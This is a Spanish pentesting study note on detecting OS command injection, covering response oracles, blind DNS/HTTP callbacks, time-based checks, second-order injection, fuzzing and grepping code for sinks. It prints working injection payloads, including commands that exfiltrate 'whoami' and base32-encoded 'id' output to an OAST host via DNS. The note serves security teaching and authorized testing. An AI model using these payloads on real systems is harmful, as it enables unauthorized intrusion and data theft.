---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - Command-Injection
  - Tipo/Deteccion
Descripción: "Metodología para confirmar una inyección cuando no ves la salida: oráculos de respuesta, exfiltración por DNS con sus límites reales y el caso de segundo orden"
Fecha de actualización: 2026-12-11
Nota previa: "[[00 - Introducción a Command Injection]]"
Nota siguiente: "[[02 - Operadores de inyección de comandos]]"
Area: "[[Command Injection.base|Command Injection]]"
---
En su forma básica, <mark style="background: #ADCCFFA6;">detectar una command injection es indistinguible de explotarla</mark>: se inyecta un operador seguido de un comando y, si la salida cambia, está confirmada. Esa definición solo describe el caso de laboratorio: entrada directa, sin sanitización, con la salida reflejada.

<mark style="background: #FFB8EBA6;">En un objetivo real ese caso es el menos frecuente</mark>. El trabajo de detección es encontrarla cuando no ves el output, cuando un WAF filtra los metacaracteres, o cuando la entrada llega al comando por un camino indirecto.

# Paso 1: dónde mirar

Cualquier funcionalidad que internamente invoque un binario con datos del usuario es candidata. Las señales:

- **Herramientas de red**: `ping`, `traceroute`, `nslookup`, `whois`, comprobadores de host, puerto o conectividad.
- **Procesado de ficheros**: conversores de PDF, miniaturas (`ImageMagick`), audio/vídeo (`ffmpeg`), antivirus, metadatos (`ExifTool` — el vector de CVE-2021-22205).
- **Administración**: backups, gestión de usuarios del sistema, tareas programadas, "ejecutar script".
- **DevOps**: wrappers de `git`, `docker`, `kubectl`, generación de informes, `sendmail`.

<mark style="background: #FF5582A6;">Mapea con un proxy ([[02 - Interceptación de peticiones|Burp/Caido]]) **todos** los parámetros que alimenten esos flujos antes de fuzzear</mark>, cabeceras y campos JSON incluidos — no solo el input visible del formulario.

# Paso 2: el oráculo, antes del payload

El error metodológico más común es lanzar `; whoami` y, al no ver nada, concluir que no hay inyección. <mark style="background: #ADCCFFA6;">Antes de inyectar un comando hay que decidir **qué observable** te va a confirmar que se ejecutó</mark>. Hay cinco, por orden de fiabilidad:

| Oráculo | Qué observas | Fiabilidad |
| - | - | - |
| **Salida reflejada** | El resultado del comando en la respuesta | Total, y la menos frecuente |
| <mark style="background: #FFB86CA6;">**Callback OOB**</mark> | Una conexión del servidor hacia tu dominio | <mark style="background: #FFB86CA6;">Total, y funciona a ciegas</mark> |
| **Mensaje de error** | Un error del intérprete, una traza, un `500` | Alta: confirma que alteras la estructura |
| **Diferencia de respuesta** | Cambio en longitud, código o contenido | Media: confirma que algo pasa, no qué |
| **Tiempo** | Latencia inducida por `sleep` | <mark style="background: #FF5582A6;">Baja: muchos falsos positivos</mark> |

<mark style="background: #8000E1A6;">El sondeo más informativo no es un comando: es un metacarácter suelto</mark>. Enviar solo un `;`, un `|` o una `'` y mirar si cambia el mensaje de error te dice si tu entrada participa en la estructura del comando, sin necesidad de que nada se ejecute. Si un `;` produce el mismo resultado que un carácter normal, probablemente la entrada está entre comillas o va como argumento de un `execve` sin shell — y eso cambia por completo lo que hay que probar después.

# Detección directa

Sobre una utilidad que ejecuta `ping -c 1 <entrada>`, la salida delata el comando aunque no tengas el código:

```text
127.0.0.1; whoami
```

Si la respuesta incluye el resultado, confirmado. El detalle de cada operador está en [[02 - Operadores de inyección de comandos]].

# Blind: out-of-band, el oráculo que de verdad funciona

Lo habitual en una aplicación moderna: el comando se ejecuta pero su salida no vuelve. La técnica fiable es <mark style="background: #ADCCFFA6;">forzar al servidor a iniciar una conexión hacia un dominio que controlas</mark>.

```bash
127.0.0.1; nslookup abc123.oast.fun        # canal DNS
127.0.0.1; curl http://abc123.oast.fun/    # canal HTTP
```

> [!important]+ Por qué el DNS gana casi siempre
> Un servidor en un entorno serio tiene **filtrado de egreso**: no puede abrir conexiones HTTP salientes arbitrarias, así que el `curl` falla y concluyes que no hay inyección. Pero <mark style="background: #FF5582A6;">la resolución DNS casi siempre funciona</mark>, porque el servidor consulta al resolver interno y **ese** sí sale a internet — es infraestructura que nadie puede bloquear sin romper la red. Si pruebas un solo canal, que sea DNS. Si el DNS funciona y el HTTP no, ya sabes además que hay filtrado de egreso, que es información útil para el informe y para el siguiente paso.

El salto de calidad: <mark style="background: #8000E1A6;">incrustar la salida de un comando en el subdominio consultado exfiltra datos en ciego total</mark>.

```bash
127.0.0.1; nslookup `whoami`.abc123.oast.fun
127.0.0.1; nslookup $(whoami).abc123.oast.fun
```

> [!warning]+ Los límites del canal DNS, que rompen la exfiltración en silencio
> El DNS no es un túnel de datos y tiene restricciones duras que hay que respetar o no llega nada:
> - **63 bytes por etiqueta** y **253 bytes** en el nombre completo. Una salida más larga que eso no se resuelve.
> - <mark style="background: #FFB8EBA6;">Solo letras, dígitos y guion</mark> en la práctica. Un `/`, un espacio o un `=` rompen la consulta — y la salida de cualquier comando los tiene.
> - El resolver **cachea**: la misma consulta dos veces puede no llegarte la segunda.
>
> Por eso la salida se codifica y se trocea. `base32` es preferible a `base64` porque no usa `+`, `/` ni distingue mayúsculas (el DNS no es sensible a ellas), y el `=` de relleno se elimina:
> ```bash
> # Trocear en etiquetas de 50 caracteres y numerarlas para reordenar
> D=$(id | base32 -w0 | tr -d '='); i=0
> echo "$D" | fold -w50 | while read c; do nslookup "$i-$c.abc123.oast.fun"; i=$((i+1)); done
> ```
> Si solo necesitas confirmar la ejecución, no exfiltres nada: un callback a un subdominio fijo basta y es mucho menos ruidoso.

## Basada en tiempo, con el rigor que exige

```bash
127.0.0.1; sleep 5                   # Linux
127.0.0.1 & ping -n 5 127.0.0.1      # Windows (ping bloqueante)
127.0.0.1 & timeout /t 5             # Windows
```

> [!warning]+ Confirma el retardo, no lo asumas
> Es el oráculo más propenso a falsos positivos: latencia de red, *rate limiting* y carga del servidor meten ruido. <mark style="background: #FFB86CA6;">Repite con varios valores (`sleep 0`, `5`, `10`) y comprueba que el retardo escala de forma proporcional</mark> antes de afirmar nada. Es el mismo rigor del [[06 - Identificar SQLi basada en tiempo|oráculo temporal en SQLi]]. Y ojo con lo contrario: un `sleep` que **no** retrasa puede significar que el comando se ejecuta de forma asíncrona, no que no se ejecute.

# El caso difícil: segundo orden

La entrada se **guarda** y el comando se ejecuta más tarde, en otro flujo: un nombre de fichero que una tarea de `cron` procesa, un campo de perfil que un script de backup incluye en una ruta, un valor que un *worker* consume de una cola. <mark style="background: #FF5582A6;">El disparo está separado del punto de entrada, así que ningún escáner lo encuentra y la detección por respuesta no sirve por definición</mark>.

El método:

1. **Sembrar** un payload con callback OOB **único por campo** en todos los campos almacenables, igual que en [[06 - Blind XSS|blind XSS]]: `;nslookup perfil-apellido.abc123.oast.fun;`.
2. **Llevar un registro** de qué sembraste y dónde, porque el callback puede llegar horas después y sin ese registro no sabrás de dónde vino.
3. **Disparar los flujos** que puedas: exportar, generar un informe, pedir un backup, forzar un reprocesado.
4. **Esperar.** Las tareas programadas se ejecutan por la noche. Un callback a las 3:00 con el identificador del campo es el hallazgo.

<mark style="background: #ADCCFFA6;">El payload tiene que sobrevivir a estar guardado</mark>: corto, sin caracteres que la base de datos trunque o transforme, y envuelto en operadores por los dos lados (`;cmd;`) para que funcione tanto si tu dato va al principio como en medio del comando.

# Fuzzing de detección

```shell-session
$ ffuf -u "https://target.htb/check?ip=127.0.0.1FUZZ" \
    -w /usr/share/seclists/Fuzzing/command-injection-commix.txt -mt ">4000"
```

`-mt ">4000"` filtra por tiempo de respuesta en milisegundos, que es lo que hace útil el fuzzing contra inyecciones ciegas: ordenas por latencia y los hits saltan a la vista. `SecLists` trae `command-injection-commix.txt`; `PayloadsAllTheThings` <mark style="background: #FFB86CA6;">mantiene la colección de referencia con variantes por SO y por filtro</mark>.

# White-box: ir directo al sink

Con acceso al código la detección es determinista. Busca los sinks y traza hacia atrás:

```shell-session
$ grep -rnE "\b(system|exec|shell_exec|passthru|popen|proc_open)\s*\(" --include="*.php" .
$ grep -rnE "child_process\.(exec|execSync)|shell\s*:\s*true" --include="*.js" --include="*.ts" .
$ grep -rnE "os\.(system|popen)|shell\s*=\s*True" --include="*.py" .
$ grep -rnE "Runtime\.getRuntime\(\)\.exec|new ProcessBuilder" --include="*.java" .
```

<mark style="background: #FFB86CA6;">Es órdenes de magnitud más rápido que el black-box</mark>, y es la base de la [[09 - Prevención de Command Injection|prevención]]. Para Java, recuerda leer **cómo** se construye la llamada: `exec(String)` no usa shell ([[00 - Introducción a Command Injection|introducción]]).

# Automatización: cuándo

- **`commix`** automatiza detección y explotación; con `--technique` afinado es <mark style="background: #ADCCFFA6;">útil cuando ya sospechas del parámetro</mark>.
- **`nuclei`** con plantillas de command injection, para barridos masivos.
- **Burp Scanner / Caido** lo detectan durante el crawling autenticado.

> [!important]+ La detección manual no es opcional
> <mark style="background: #FFB8EBA6;">Las herramientas fallan en contextos raros</mark> —JSON anidado, doble codificación, segundo orden, filtros parciales— y <mark style="background: #FF5582A6;">generan ruido que dispara WAFs y rate limits</mark>. Identifica el contexto a mano y lanza la herramienta afinada solo al punto exacto. El arsenal completo está en [[10 - Arsenal de herramientas para Command Injection]].

Confirmada la inyección, el siguiente paso es dominar los operadores y el contexto en el que aterriza tu entrada: [[02 - Operadores de inyección de comandos]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — OS command injection: blind detection](https://portswigger.net/web-security/os-command-injection#blind-os-command-injection-vulnerabilities)
> - [RFC 1035 §2.3.4 — límites de etiqueta y nombre DNS](https://datatracker.ietf.org/doc/html/rfc1035#section-2.3.4) (63 y 255 octetos)
> - [PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection) · [interactsh](https://github.com/projectdiscovery/interactsh) · [SecLists](https://github.com/danielmiessler/SecLists)
